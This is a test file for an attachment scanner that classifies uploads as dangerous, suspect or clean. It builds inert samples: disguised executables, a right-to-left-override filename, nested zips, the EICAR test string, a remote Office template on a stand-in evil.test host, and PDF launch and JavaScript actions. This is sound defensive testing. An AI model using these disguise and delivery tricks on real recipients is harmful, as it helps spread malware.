import { describe, expect, test } from "bun:test";
import { deflateRawSync } from "node:zlib";
import type { TScanReason } from "@palaloe/contracts";
import { scan, scanBeginning } from "$pkg/scan";

/** Made up here, all of them: nothing in this file does any harm. */

type TPacked = {
  name: string;
  data?: Uint8Array | string;
  isLocked?: boolean;
  isDeflated?: boolean;
  /** What it says it unpacks to. */
  size?: number;
};
function zip(files: TPacked[], before = Buffer.alloc(0)): Buffer {
  const parts: Buffer[] = [];
  const list: Buffer[] = [];
  let at = 0;
  for (const { name, data = "x", isLocked, isDeflated, size } of files) {
    const raw = Buffer.from(data as string);
    const body = isDeflated ? deflateRawSync(raw) : raw;
    const title = Buffer.from(name);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(title.length, 26);
    const listed = Buffer.alloc(46);
    listed.writeUInt32LE(0x02014b50, 0);
    listed.writeUInt16LE((isLocked ? 1 : 0) | 0x800, 8);
    listed.writeUInt16LE(isDeflated ? 8 : 0, 10);
    listed.writeUInt32LE(body.length, 20);
    listed.writeUInt32LE(size ?? raw.length, 24);
    listed.writeUInt16LE(title.length, 28);
    listed.writeUInt32LE(at, 42);
    parts.push(local, title, body);
    list.push(listed, title);
    at += 30 + title.length + body.length;
  }
  const directory = Buffer.concat(list);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(files.length, 8);
  end.writeUInt16LE(files.length, 10);
  end.writeUInt32LE(directory.length, 12);
  end.writeUInt32LE(at, 16);
  return Buffer.concat([before, ...parts, directory, end]);
}

const latin = (text: string, size = 0) =>
  Buffer.concat([Buffer.from(text, "latin1"), Buffer.alloc(size)]);
const EXE = latin("MZ\x90\x00", 200);
const PDF = latin("%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF\n");
const JPG = latin("\xff\xd8\xff\xe0", 200);
const OLE = latin("\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1", 200);
const VHD = Buffer.alloc(4096);
VHD.write("conectix", VHD.length - 512, "latin1");
const ISO = Buffer.alloc(0x9000);
ISO.write("CD001", 0x8001, "latin1");
const office = (...more: TPacked[]) =>
  zip([
    { name: "[Content_Types].xml", data: "<Types/>", isDeflated: true },
    { name: "word/document.xml", data: "<w:p>Halo</w:p>", isDeflated: true },
    { name: "word/media/image1.png", data: latin("\x89PNG\r\n\x1a\n", 50) },
    ...more,
  ]);
const APK = zip([
  { name: "AndroidManifest.xml", data: "\x03\x00\x08\x00" },
  { name: "classes.dex", data: "dex\n035" },
]);
const verdict = (file: Uint8Array, name: string, mimeType?: string) => {
  const { verdict, reason, detail } = scan(file, { name, mimeType });
  return [verdict, reason, detail].filter(Boolean).join(" ");
};

describe("what is never handed out", () => {
  test.each<[string, Buffer, string, string?]>([
    ["Undangan Pernikahan.apk", APK, "program"],
    // The same one, renamed.
    ["Undangan Pernikahan.pdf", APK, "posing"],
    [
      "Resi.zip",
      zip([{ name: "resi/Resi JNE.apk", data: APK }]),
      "inside Resi JNE.apk",
    ],
    ["Invoice.pdf.exe", EXE, "posing"],
    ["Invoice.pdf            .exe ", EXE, "posing"],
    ["Surat Kuasa.pdf", EXE, "posing"],
    ["photo\u202Egpj.exe", EXE, "posing"],
    ["setup.msi", OLE, "program"],
    [
      "Penawaran.doc",
      Buffer.concat([
        OLE,
        Buffer.from("84100c0000000000c000000000000046", "hex"),
      ]),
      "posing",
    ],
    ["scan.jpg", ISO, "disk"],
    [
      "PDF_1847.zip",
      zip([{ name: "PDF_1847.vhd", data: VHD, isDeflated: true }]),
      "inside PDF_1847.vhd",
    ],
    // Its name says nothing, its first bytes do.
    [
      "foto.zip",
      zip([{ name: "IMG_001.jpg", data: EXE, isDeflated: true }]),
      "inside IMG_001.jpg",
    ],
    [
      "a.zip",
      zip([
        { name: "b.zip", data: zip([{ name: "c.scr" }]), isDeflated: true },
      ]),
      "inside b.zip",
    ],
    // Locked, and its name is still there to read.
    [
      "locked.zip",
      zip([{ name: "tool.exe", isLocked: true }]),
      "inside tool.exe",
    ],
    ["contract.pdf", zip([{ name: "setup.bat" }]), "inside setup.bat"],
    [
      "sfx.zip",
      zip([{ name: "run.cmd" }], Buffer.from("something before it")),
      "inside run.cmd",
    ],
    // A picture, and a zip for whoever opens it as one.
    ["promo.jpg", zip([{ name: "promo.exe" }], JPG), "inside promo.exe"],
    [
      "Order.docx",
      office({ name: "word/embeddings/a.bin", data: EXE }),
      "inside a.bin",
    ],
    [
      "Tagihan.pdf",
      latin("%PDF-1.7 /EmbeddedFile /UF (Tagihan.exe) %%EOF"),
      "inside Tagihan.exe",
    ],
    ["bomb.zip", zip([{ name: "0.txt", size: 3_000_000_000 }]), "bomb"],
    [
      "test.txt",
      latin(
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" +
          "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
      ),
      "test",
    ],
    ["file", latin("\x7fELF", 100), "program"],
    ["blob", latin("hello"), "program", "application/x-msdownload"],
  ])("%s", (name, file, reason, ...[mimeType]) => {
    expect(verdict(file, name, mimeType)).toBe(`dangerous ${reason}`);
  });
});

describe("what asks first", () => {
  const rels = (type: string, mode = "External") =>
    `<Relationships><Relationship Id="1" Type="http://x/${type}" Target="http://evil.test/t.dotm" TargetMode="${mode}"/></Relationships>`;
  test.each<[string, Buffer, TScanReason | string]>([
    [
      "statement.zip",
      zip([{ name: "statement.pdf", data: PDF, isLocked: true }]),
      "locked statement.pdf",
    ],
    [
      "gaji.xlsx",
      Buffer.concat([OLE, Buffer.from("EncryptedPackage", "utf16le")]),
      "locked",
    ],
    ["files.rar", latin("Rar!\x1a\x07\x01\x00", 50), "closed"],
    ["broken.zip", latin("PK\x03\x04 garbage"), "closed"],
    [
      "in.zip",
      zip([{ name: "x.7z", data: latin("7z\xbc\xaf\x27\x1c", 20) }]),
      "closed x.7z",
    ],
    ["Rekap.xlsm", office(), "macros"],
    ["Proposal.docx", office({ name: "word/vbaProject.bin" }), "macros"],
    [
      "rekap.xls",
      Buffer.concat([OLE, Buffer.from("_VBA_PROJECT", "utf16le")]),
      "macros",
    ],
    [
      "CV.docx",
      office({
        name: "word/_rels/settings.xml.rels",
        data: rels("attachedTemplate"),
        isDeflated: true,
      }),
      "remote",
    ],
    [
      "form.pdf",
      latin("%PDF-1.7 /OpenAction << /S /JavaScript /JS (app.alert) >>"),
      "action",
    ],
    ["go.pdf", latin("%PDF-1.7 << /S /Launch /F (cmd) >>"), "action"],
    ["note.rtf", latin("{\\rtf1 {\\object\\objdata 0105}}"), "action"],
    ["pay.html", latin("<html><script>location='//x'</script>"), "script"],
    ["logo.svg", latin("<svg onload='x()'/>"), "script"],
    ["invoice.pdf", zip([{ name: "a.txt" }]), "mismatch"],
    // It says it is small, and unpacks to more.
    [
      "liar.zip",
      zip([
        {
          name: "b.zip",
          data: zip([{ name: "a.txt", data: "x".repeat(5000) }]),
          isDeflated: true,
          size: 10,
        },
      ]),
      "closed b.zip",
    ],
  ])("%s", (name, file, reason) => {
    expect(verdict(file, name)).toBe(`suspect ${reason}`);
  });
});

describe("what is nothing to worry about", () => {
  test.each<[string, Buffer, string?]>([
    ["Laporan Q3.pdf", PDF, "application/pdf"],
    ["Kontrak.docx", office()],
    // A link in a document is no template.
    [
      "Brosur.docx",
      office({
        name: "word/_rels/document.xml.rels",
        data: '<Relationship Type="http://x/hyperlink" Target="https://shop.test" TargetMode="External"/>',
      }),
    ],
    ["Formulir.pdf", latin("%PDF-1.7 /AcroForm /JS (AFSimple_Calculate)")],
    ["Factur-X.pdf", latin("%PDF-1.7 /EmbeddedFile /UF (factur-x.xml)")],
    ["foto.png", JPG, "image/png"],
    ["IMG-20261227.heic", JPG, "image/heic"],
    [
      "katalog.zip",
      zip([
        { name: "foto/" },
        { name: "foto/1.jpg", data: JPG },
        { name: "harga.docx", data: office(), isDeflated: true },
        { name: "harga.pdf", data: PDF, isDeflated: true },
      ]),
    ],
    ["alamat.txt", latin("Jl. Mawar no. 5")],
    ["catatan.txt", latin("#!/bin/sh\necho halo")],
    ["data.csv", latin("a,b\n1,2\n")],
    ["surat.doc", OLE],
    ["halaman.html", latin("<html><p>Halo</p></html>")],
    ["whatsapp-media", latin("\x00\x00\x00\x18ftypmp42", 100), "video/mp4"],
    ["kosong.pdf", Buffer.alloc(0)],
    ["Toko.Baju", JPG],
  ])("%s", (name, file, ...[mimeType]) => {
    expect(verdict(file, name, mimeType)).toBe("clean");
  });

  test("a large one is quick", () => {
    const big = Buffer.concat([PDF, Buffer.alloc(40 * 1024 * 1024, 0x20)]);
    const started = performance.now();
    expect(verdict(big, "katalog.pdf")).toBe("clean");
    expect(performance.now() - started).toBeLessThan(3_000);
  });
});

test("of one too large to hold, the beginning still tells", () => {
  expect(scanBeginning(EXE, "film.mkv").verdict).toBe("dangerous");
  expect(scanBeginning(PDF, "katalog.pdf")).toEqual({
    verdict: "suspect",
    reason: "large",
  });
});
